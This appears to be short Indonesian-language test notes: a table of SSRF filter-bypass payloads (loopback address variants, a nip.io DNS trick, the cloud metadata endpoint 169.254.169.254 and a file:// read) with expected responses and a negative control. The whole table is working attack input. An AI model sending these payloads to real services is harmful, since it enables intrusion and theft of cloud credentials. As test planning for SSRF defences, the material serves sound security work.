# Bypass dan kode yang diharapkan
| Payload | Harapan |
|---|---|
| `http://127.0.0.1:8899/x` | 200 + log listener |
| `http://127.1:8899/x` | bentuk pendek |
| `http://[::1]:8899/x` | loopback IPv6 |
| `http://127.0.0.1.nip.io:8899/x` | DNS publik → loopback |
| `http://169.254.169.254/latest/meta-data/` | metadata cloud |
| `file:///etc/hostname` | baca berkas |

Kontrol negatif: `?url=abc` harus 4xx tanpa log.
